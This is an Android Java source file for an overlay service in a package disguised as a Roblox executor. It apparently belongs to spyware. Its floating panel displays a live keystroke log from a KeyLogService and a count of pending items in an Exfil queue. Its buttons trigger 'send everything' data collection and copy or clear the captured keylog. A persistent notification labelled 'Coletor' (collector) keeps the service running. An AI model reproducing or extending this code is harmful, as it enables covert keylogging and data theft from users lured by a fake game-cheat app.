package com.roblox.exercutor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

public class OverlayService extends Service {

    private WindowManager wm;
    private View bolha;
    private LinearLayout painel;
    private TextView console;
    private final Handler h = new Handler(Looper.getMainLooper());
    private WindowManager.LayoutParams pBolha, pPainel;
    private boolean rodando = true;

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public void onCreate() {
        super.onCreate();
        Alvo.setCtx(this);
        canal();
        if (Build.VERSION.SDK_INT >= 26) startForeground(1, notificacao());
        else startForeground(1, new Notification());
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        try { montar(); } catch (Throwable ignored) { }
        h.postDelayed(atualizar, 1500);
    }

    private void canal() {
        if (Build.VERSION.SDK_INT < 26) return;
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (nm == null) return;
        NotificationChannel ch = new NotificationChannel("venice", "Coletor", NotificationManager.IMPORTANCE_MIN);
        nm.createNotificationChannel(ch);
    }

    private Notification notificacao() {
        PendingIntent pi = PendingIntent.getActivity(this, 0, new Intent(this, MainActivity.class),
                Build.VERSION.SDK_INT >= 23 ? PendingIntent.FLAG_IMMUTABLE : 0);
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, "venice")
                : new Notification.Builder(this);
        return b.setContentTitle("Coletor ativo")
                .setContentText("toque para abrir")
                .setSmallIcon(android.R.drawable.ic_menu_view)
                .setContentIntent(pi)
                .setOngoing(true)
                .build();
    }

    private void montar() {
        int tipo = Build.VERSION.SDK_INT >= 26
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_PHONE;

        pBolha = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.WRAP_CONTENT, WindowManager.LayoutParams.WRAP_CONTENT,
                tipo,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                android.graphics.PixelFormat.TRANSLUCENT);
        pBolha.gravity = Gravity.TOP | Gravity.START;
        pBolha.x = 20;
        pBolha.y = 220;

        GradientDrawable bg = new GradientDrawable();
        bg.setShape(GradientDrawable.OVAL);
        bg.setColor(Color.parseColor("#CC111111"));
        bg.setStroke(2, Color.parseColor("#00E0A0"));

        TextView tv = new TextView(this);
        tv.setText("V");
        tv.setTextColor(Color.parseColor("#00E0A0"));
        tv.setTextSize(18);
        tv.setGravity(Gravity.CENTER);
        tv.setTypeface(null, android.graphics.Typeface.BOLD);
        tv.setBackground(bg);
        bolha = tv;

        tv.setOnTouchListener(new View.OnTouchListener() {
            int x0, y0;
            float tX, tY;
            boolean arrastou;

            @Override
            public boolean onTouch(View v, MotionEvent e) {
                switch (e.getAction()) {
                    case MotionEvent.ACTION_DOWN:
                        x0 = pBolha.x; y0 = pBolha.y; tX = e.getRawX(); tY = e.getRawY(); arrastou = false;
                        return true;
                    case MotionEvent.ACTION_MOVE:
                        int dx = (int) (e.getRawX() - tX), dy = (int) (e.getRawY() - tY);
                        if (Math.abs(dx) > 8 || Math.abs(dy) > 8) arrastou = true;
                        pBolha.x = x0 + dx; pBolha.y = y0 + dy;
                        try { wm.updateViewLayout(bolha, pBolha); } catch (Throwable ignored) { }
                        return true;
                    case MotionEvent.ACTION_UP:
                        if (!arrastou) alternar();
                        return true;
                }
                return false;
            }
        });

        wm.addView(bolha, pBolha);

        pPainel = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT, 760, tipo,
                WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                android.graphics.PixelFormat.TRANSLUCENT);
        pPainel.gravity = Gravity.BOTTOM;
        pPainel.y = 40;
        pPainel.x = 20;
        pPainel.width = WindowManager.LayoutParams.MATCH_PARENT - 60;

        painel = new LinearLayout(this);
        painel.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable fundo = new GradientDrawable();
        fundo.setCornerRadius(28);
        fundo.setColor(Color.parseColor("#F00A0A0A"));
        fundo.setStroke(2, Color.parseColor("#00E0A0"));
        painel.setBackground(fundo);
        painel.setPadding(22, 22, 22, 22);
        painel.setVisibility(View.GONE);

        LinearLayout barra = new LinearLayout(this);
        barra.setOrientation(LinearLayout.HORIZONTAL);

        barra.addView(botao("ENVIAR TUDO", () -> {
            Coletor.tudo();
            escrever("> coleta disparada");
        }));
        barra.addView(botao("COPIAR", () -> {
            KeyLogService s = KeyLogService.obter();
            String t = s == null ? "" : s.getLog();
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("log", t));
            escrever("> log copiado (" + t.length() + ")");
        }));
        barra.addView(botao("LIMPAR", () -> {
            KeyLogService s = KeyLogService.obter();
            if (s != null) s.limpar();
            console.setText("");
        }));
        painel.addView(barra);

        ScrollView sc = new ScrollView(this);
        console = new TextView(this);
        console.setTextColor(Color.parseColor("#DDDDDD"));
        console.setTextSize(10);
        console.setTypeface(android.graphics.Typeface.MONOSPACE);
        console.setText("aguardando...\n");
        sc.addView(console);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        lp.topMargin = 14;
        painel.addView(sc, lp);
    }

    private Button botao(String rotulo, Runnable acao) {
        Button b = new Button(this);
        b.setText(rotulo);
        b.setTextSize(9);
        b.setTextColor(Color.parseColor("#00E0A0"));
        b.setBackgroundColor(Color.parseColor("#151515"));
        b.setPadding(6, 6, 6, 6);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp.rightMargin = 8;
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> { try { acao.run(); } catch (Throwable ignored) { } });
        return b;
    }

    private void alternar() {
        if (painel == null) return;
        try {
            if (painel.getParent() == null) {
                wm.addView(painel, pPainel);
                painel.setVisibility(View.VISIBLE);
            } else {
                painel.setVisibility(painel.getVisibility() == View.VISIBLE ? View.GONE : View.VISIBLE);
            }
        } catch (Throwable ignored) { }
    }

    private void escrever(String t) {
        if (console != null) console.append(t + "\n");
    }

    private final Runnable atualizar = new Runnable() {
        @Override
        public void run() {
            if (!rodando) return;
            try {
                KeyLogService s = KeyLogService.obter();
                if (s != null && console != null) {
                    String log = s.getLog();
                    if (!log.isEmpty()) console.setText(log.length() > 6000 ? log.substring(log.length() - 6000) : log);
                }
                escrever("fila: " + Exfil.pendentes());
            } catch (Throwable ignored) { }
            h.postDelayed(this, 3000);
        }
    };

    @Override
    public void onDestroy() {
        rodando = false;
        h.removeCallbacks(atualizar);
        try { if (painel != null && painel.getParent() != null) wm.removeView(painel); } catch (Throwable ignored) { }
        try { if (bolha != null && bolha.getParent() != null) wm.removeView(bolha); } catch (Throwable ignored) { }
        super.onDestroy();
    }
}
